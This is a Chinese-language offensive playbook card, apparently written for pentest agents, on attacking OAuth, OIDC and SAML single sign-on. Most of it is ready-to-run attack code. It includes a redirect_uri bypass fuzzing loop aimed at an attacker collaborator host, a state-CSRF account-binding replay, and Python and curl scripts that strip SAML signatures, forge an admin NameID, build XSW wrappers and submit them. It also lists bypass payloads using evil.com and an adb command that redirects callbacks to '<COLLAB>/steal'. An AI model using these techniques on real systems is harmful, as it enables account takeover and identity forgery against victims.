---
name: oauth-saml-sso
aliases: ["跳到sso子域去了", "saml断言能不能伪造", "登录页带SAMLRequest", "单点登录能不能绕过去", "openid配置泄露了"]
description: >-
  单点登录信任面工序。触发：登录跳转到 idp./sso./login. 子域、URL 出现
  redirect_uri/code/state、有 SAMLRequest/SAMLResponse、有 .well-known/openid-configuration。
  产出：可用的断言伪造/回调劫持路径 + 身份绑定是否可被劫持的结论。
group: auth
chain_stage: ② 认证面·联邦信任
absorbed:
  - identity-federation
  - oauth2-password-grant
  - SAML XSW / 签名排除
version: 1.0.0
---

# OAuth / OIDC / SAML 信任面

## 一、触发信号

- 点登录被 302 到 `idp.` / `sso.` / `auth.` / `login.microsoftonline.com` / `keycloak`。
- URL 出现 `?client_id=&redirect_uri=&response_type=code&state=`，或 POST body 里有 `SAMLResponse=`。
- 存在 `/.well-known/openid-configuration`、`/realms/<realm>/.well-known/...`、`/saml2/idp/metadata.php`、`/FederationMetadata/2007-06/FederationMetadata.xml`。
- 有「用微信/Google/企业微信登录」或「绑定第三方账号」入口（绑定面就是接管面）。

## 二、判据四档

| 档 | 门槛 | 记什么 |
|---|---|---|
| `confirmed` | 用自己的 IdP 身份/伪造断言，在**未持有受害者口令**的情况下拿到受害会话，或把自己的身份绑到目标会话上，且浏览器实测能看到目标账号数据 | 流程 + 篡改点 + 落地响应 |
| `unverified` | `redirect_uri` 被接受但没带 `code`；断言被接受但落进新建账号 | 请求 + 响应 + 缺的那一步 |
| `hint` | `state` 固定/缺失、`nonce` 未校验、PKCE 未强制、metadata 暴露签名证书、`client_secret` 在前端 bundle | 缺失项 + 请求坐标 |
| `false-positive` | 只回一个到登录页的 302；`redirect_uri` 被拒跳的是错误页；自建 IdP 上「能注册」被当联邦接管 | 排除原因 + 响应原文 |

硬门槛：① 跳转成功 ≠ 拿到 code，前缀匹配时能跳到攻击者域但**不带 code**，那只是开放重定向；② 断言被接受要看它**绑给了谁**，落进新建空账号是注册不是冒充；③ SAML 重放要证明 `InResponseTo`/`NotOnOrAfter` 都没被校验。

## 三、命令

### 3.1 摸 client 面 + redirect_uri 绕过矩阵（逐条单变量）

```bash
curl -sk "https://<TARGET>/.well-known/openid-configuration" | python3 -m json.tool | head -40
curl -sk "https://<TARGET>/login" | grep -oE 'client_id=[A-Za-z0-9_-]+|redirect_uri=[^"&]+' | sort -u

CB='https://<TARGET>/callback'; AE='https://<COLLAB>/cb'
for U in "$AE" "$AE/../callback" "$CB@$AE" "$CB.$AE" "$CB%2f..%2f..%2f@$AE" \
         "$AE%23@$CB" "$AE?next=$CB" "$CB/../../redirect?u=$AE" "$CB%00.$AE" "http://$CB" "$CB/"; do
  printf '%-58s ' "$U"
  curl -sk -o /dev/null -w '%{http_code} %{redirect_url}\n' -G \
    --data-urlencode "client_id=<CLIENT_ID>" --data-urlencode "redirect_uri=$U" \
    --data-urlencode "response_type=code" --data-urlencode "scope=openid profile" \
    --data-urlencode "state=abc123" "https://<TARGET>/oauth2/authorize"
done
```

三个层次别混：`302` 到 `<COLLAB>` 且 Location **带 `code=`** ⇒ 劫持成立 `confirmed`；带不了 code ⇒ 只是开放重定向，记 `hint`（可串别的链）；`400 invalid_redirect_uri` ⇒ 该校验严，换 `client_id`（移动端/旧版常更松）重跑同一矩阵。另外三条高价值变体：**默认客户端**（`client_id` 给 `default`/`test`/`mobile`）、**通配子域**（`https://*.example.com/cb`）、**路径后缀匹配**（`$CB/extra`）。

### 3.2 state 缺失 → 绑定 CSRF

```bash
for i in 1 2; do
  curl -sk -o /dev/null -w '%{redirect_url}\n' -G \
    --data-urlencode "client_id=<CLIENT_ID>" --data-urlencode "redirect_uri=https://<TARGET>/bind/callback" \
    --data-urlencode "response_type=code" --data-urlencode "scope=snsapi_login" \
    "https://<TARGET>/oauth/authorize" | grep -oE '[?&]state=[^&]*'
done
# 回放：把自己的 code + state 拼成链接，让受害者在登录态下打开
# https://<TARGET>/bind/callback?code=<MY_CODE>&state=wx_login
```

判据：两次 `state` 相同（如硬编码 `wx_login`）且服务端不校验会话绑定 ⇒ 受害者在登录态点开链接后，**攻击者的社交身份被绑到受害者账号**，随后攻击者用自己的社交号免密登录 —— `confirmed`（要截图受害者账号的绑定列表里出现攻击者身份）。

顺手三条低成本检查：`nonce` 未校验（改 id_token 里的 nonce 重放）、PKCE 降级（不带 `code_challenge` 再走一次授权看是否仍发 code）、code 复用（同一 code 连发两次是否仍换出 token）、`client_secret` 出现在前端 bundle（`grep -r 'client_secret' assets/`）。任一成立是 `hint` 起，能换成**别人身份**的会话才是 `confirmed`。

### 3.3 SAML：metadata 与签名证书

```bash
curl -sk "https://<TARGET>/saml2/idp/metadata.php" -o /tmp/idp.xml
curl -sk "https://<TARGET>/FederationMetadata/2007-06/FederationMetadata.xml" -o /tmp/adfs.xml
grep -oE 'entityID="[^"]+"|Location="[^"]+"' /tmp/idp.xml | sort -u
python3 - <<'PY'
import re, base64
x = open('/tmp/idp.xml').read()
for c in re.findall(r'<X509Certificate>(.*?)</X509Certificate>', x, re.S):
    der = base64.b64decode(re.sub(r'\s+', '', c)); open('/tmp/idp.crt.der','wb').write(der)
    print("cert bytes:", len(der))
PY
openssl x509 -inform DER -in /tmp/idp.crt.der -noout -subject -dates
```

### 3.4 解 SAMLResponse（两种 binding）

```bash
echo '<SAMLResponse_B64>' | base64 -d | xmllint --format - | head -60        # POST binding
echo '<SAMLREQUEST_B64>' | python3 -c "import sys,base64,zlib;print(zlib.decompress(base64.b64decode(sys.stdin.read().strip()),-15).decode())"
python3 -c "import base64,zlib;print(base64.b64encode(zlib.compress(open('/tmp/evil.xml','rb').read())[2:-4]).decode())"   # 压回去
```

### 3.5 断言篡改四式

```text
① 签名排除：删掉 <ds:Signature> 整块，只留改过的 Assertion
② XSW（签名包装）：把真正已签的 Assertion 搬进伪造 Response，再插一块改过的
   —— 验签取「第一块」而取身份取「最后一块」就通
③ 注释注入 NameID：<NameID>admin@corp.com<!---->.evil.com</NameID>
④ 自签证书替换：把 metadata 里的 X509Certificate 换成自己的公钥，用自己私钥重签
```

```bash
python3 - <<'PY'
import re
x = open('/tmp/orig.xml').read()
x = re.sub(r'<ds:Signature.*?</ds:Signature>', '', x, flags=re.S)      # 签名排除
x = re.sub(r'<NameID[^>]*>.*?</NameID>',
           '<NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">admin@corp.com</NameID>',
           x, flags=re.S)
open('/tmp/evil.xml','w').write(x)
PY
base64 -w0 /tmp/evil.xml > /tmp/evil.b64
curl -sk -X POST "https://<TARGET>/saml/consume" --data-urlencode "SAMLResponse@/tmp/evil.b64" -c /tmp/jar -D - -o /dev/null
```

判据：带 `Set-Cookie` 且随后能进目标账号页面 ⇒ `confirmed`；回「签名校验失败」⇒ 验签正常，转 XSW；回「Invalid Request」⇒ 在 XML 解析层被拒，改注释注入。

### 3.6 XSW 生成

```bash
cat > /tmp/xsw.py <<'PY'
import re, sys
src = open(sys.argv[1]).read(); dst = sys.argv[2]
signed = re.search(r'<saml:Assertion.*?</saml:Assertion>', src, re.S).group(0)     # 已签断言
forged = re.sub(r'<NameID[^>]*>.*?</NameID>', '<NameID>admin@corp.com</NameID>', signed, flags=re.S)
body   = signed + '\n' + forged                    # 两种顺序都要试
open(dst,'w').write(re.sub(r'<saml:Assertion.*?</saml:Assertion>', body, src, flags=re.S, count=1))
print("wrote", dst)
PY
python3 /tmp/xsw.py /tmp/orig.xml /tmp/evil.xml
base64 -w0 /tmp/evil.xml > /tmp/evil.b64
curl -sk -X POST "https://<TARGET>/saml/consume" --data-urlencode "SAMLResponse@/tmp/evil.b64" -c /tmp/jar -D - -o /dev/null
```

### 补充：hunt-oauth 的可执行细节

**`redirect_uri` 前缀匹配过 ≠ 浏览器会跳过去（本条决定报告是 Critical 还是 Low）**

服务端只做 `startswith` 时，能过校验的串有一半浏览器根本不会解析到攻击者域：

| 服务端前缀 | payload | 过校验 | 浏览器实际落到 | 可用 |
|---|---|---|---|---|
| `https://acme.example`（无斜杠） | `https://acme.example@evil.com/cb` | ✅ | **evil.com**（`@` 在 authority 段 = userinfo） | 是 |
| `https://acme.example/`（带斜杠） | `https://acme.example/@evil.com/cb` | ✅ | acme.example（`@` 已在路径里） | 否 |
| 子串匹配 | `https://acme.example.evil.com/cb` | ✅ | acme.example.evil.com | 是 |
| 带斜杠 + 规范化 `..` | `https://acme.example/../../@evil.com/cb` | ✅ | acme.example（路径归一化） | 通常否 |
| Chromium 特例 | `https://acme.example/\@evil.com/cb` | ✅ | 把 `\` 当 `/`，仍在 acme.example | 通常否 |

规则：WHATWG 解析器**只在 authority 段（`://` 之后第一个 `/` 之前）**识别 userinfo，进了路径 `@` 就是普通字符；服务端的字符串前缀检查不建模这一点。**先确认浏览器真的跳到攻击者域，再谈拿 code。**

**其余高命中绕过**：`#` 混淆 `https://evil.com#legit.com`、开放重定向链 `redirect_uri=https://legit.com/logout?next=https://evil.com`（白名单域上有 open redirect 就等于白名单失效）、参数污染 `?redirect_uri=<合法>&redirect_uri=<攻击者>`、编码斜杠 `legit.com%2F@evil.com`、路径穿越 `https://legit.com/oauth/callback/../../redirect?url=https://evil.com`、**IDN 同形字**（`https://oauth.šemrush.com` → punycode `xn--emrush-9jb.com`，可过只检查 ASCII 的校验）、**后缀混淆**（`slack.com.attacker.com`）。

**`response_type` 互换**：只对 `code` 做了校验的端点强制 `response_type=token`；再配合 callback 页把 `location.hash` 送去 analytics / `postMessage` 给父窗（片段不进 Referer，但 JS 会读），token 就从 hash 里被搬走。

**Pass-The-Token（社交登录接管里最常见的一类）**：信任方拿**攻击者签发/攻击者所属 app 的** token 调 `/me`，却不校验 `token.app_id` 是否属于自己 ⇒ 攻击者用自己被信任的 app 换出的 token 骗过 RP。检查点：`/me` 拿到的 `id/email` 是否与本地账号可绑定、`email_verified` 是否被尊重。

**Referer 泄漏 access_token**：callback 页 URL 里带 `access_token=` 时，页面上任何第三方 GET（语言切换、埋点、外链图）都会把它写进 `Referer`：抓 callback 页的所有出站请求（`grep -E 'fetch\(|XMLHttpRequest|img\.src|script\.src'`），或直接带 `Referer: https://evil.com` 打一次。

**token 端点不检查前置步骤**：跳过邮箱验证直接换票——`POST /oauth/token`，`grant_type=password` 用未验证账号，或 `grant_type=authorization_code` + 已捕获 code + `client_id`，拿到全权限 token 即成立（GitLab 型认证绕过）。

**PKCE / nonce 的「部分强制」缺口**：不带 `code_challenge` 再走一遍授权，仍发 code ⇒ PKCE 没强制（legacy 客户端与移动端常被豁免）；`nonce` 若只在前端 JS 校验、或只在首次请求校验而 refresh 时不校验，都可重放。

**移动端深链**：`adb shell am start -a android.intent.action.VIEW -d "target-app://push_notification_webview?url=https://<COLLAB>/steal"`，WebView 不校验 host 就能把 OAuth 回调搬到攻击者域。

**判据口径**：只泄漏 `state` 或只拿到一个 302 = Low；必须**完成 code→token 交换并证明拿到受害者会话**才写 Critical。

### 补充：offensive-oauth 的可执行细节

**code 注入的反方向（本卡 §3.2 只写了「攻击者身份绑给受害者」，另一头同样成立）**：把**受害者**的授权 code 注入**攻击者自己的会话**回调 → 受害者的社交/联邦身份被绑进攻击者账号 → 之后攻击者用「登录受害者的第三方账号」路径进入。两个方向都测：谁的 code、谁的 session。

**资源服务器把 `id_token` 当 `access_token` 收**：用登录拿到的 `id_token` 直接调业务 API，若通过（且 `aud`/`token_type` 不校验）就是「登录票据 = 数据票据」，一条 token 打通全部接口。

**OAuth 2.1 基线即发现点**：还在给 `response_type=token`（implicit，token 直接进 URL 片段）或 `grant_type=password`（ROPC）发凭据的，本身就可以写成弱实现——片段里的 token 会被 callback 页的第三方请求带进 `Referer`/埋点。

**alg 混淆是 OAuth → 后端的横移一步**：OIDC 的 `id_token` 若是 HS256 且密钥可猜/可泄露，直接伪造 `sub` 换身份（细节归 `jwt-abuse`，这里只负责发现票据形态）。

**token 存放位置决定同一条洞的定级**：token 在 `localStorage`/`sessionStorage` ⇒ 任意 XSS 直接拿票（升链）；只有 `__Host-` + httpOnly cookie 才算抗 XSS 的形态。

## 四、升级路径

| 拿到什么 | 下一步 | 交给哪张卡 |
|---|---|---|
| `redirect_uri` 带 code 的劫持 | 换受害者会话 → 取数 | `account-takeover-chain` |
| 绑定 CSRF（社交身份绑我） | 用自己社交号免密登目标 | `account-takeover-chain` |
| SAML 签名排除/XSW 通 | 冒充任意 NameID 进管理面 | `api-data-exfil` |
| Golden SAML（拿到签名证书+私钥） | 离线签任意断言 | 本卡 §3.5 ④ |
| `client_secret` 在前端 | 离线换 token，不再需要浏览器 | `jwt-abuse` |
| 联邦面全阴 | 回凭据/会话面 | `credential-attack` |

## 五、常见假阴性

1. **只试精确匹配就收线**：前缀匹配、子域通配、路径后缀、`@`、`%2f`、`#` 各自独立判定，一次只改一个变量。
2. **只看 `code` 不看绑定结果**：换成 token 后落进**新建空账号**被写成「接管成功」。看 `sub`/`NameID` 最终绑到哪个本地账号。
3. **`state` 存在就当有校验**：存在但硬编码是最常见形态，两次请求比一次就知道。
4. **SAML 只改不签**：改完把原签名一起搬过去当然不匹配；要么删签名，要么保留原签名只换结构（XSW）。
5. **`InResponseTo` 未校验当 replay**：要证明 replay，得同时证明 `NotOnOrAfter`/`IssueInstant` 也没查。
6. **用自建 IdP 身份冒充受害者**：自建账号进目标 = 注册。判据只能是「拿到了别人已有的会话/数据」。
7. **302 就当开放重定向成立**：跳回登录页也是 302，看 `Location` 里有没有 `code`。

## 六、清理与留痕

- `<COLLAB>` 只用来收回调，跑完关掉；`<VPS>` 上的伪造 JWKS/证书目录用完删除。
- 落地：`runs/sso-<target>/flow.txt`、`matrix.txt`（redirect_uri 矩阵结果）、`saml/`（orig.xml、evil.xml、响应）。
- 自建 IdP 账号与测试 client 用完在目标侧清理；绑到自己社交号的测试绑定**必须解绑**并写进交付说明。
- 断言伪造类证据要带时间戳，`NotOnOrAfter` 过期后不可复现。

## 七、与相邻卡分工

- `jwt-abuse`：OIDC 发出的 `id_token`/`access_token` 的算法与密钥问题在那边；本卡管流程与信任关系。
- `password-reset-ato`：`login-actions/reset-credentials` 一类重置旁路在那卡。
- `account-takeover-chain`：能登之后怎么变成接管别人。
- `mfa-bypass`：联邦登录不经过 2FA 这条，判定在那卡收口。
- `api-data-exfil`：进管理面之后的取数与定级。
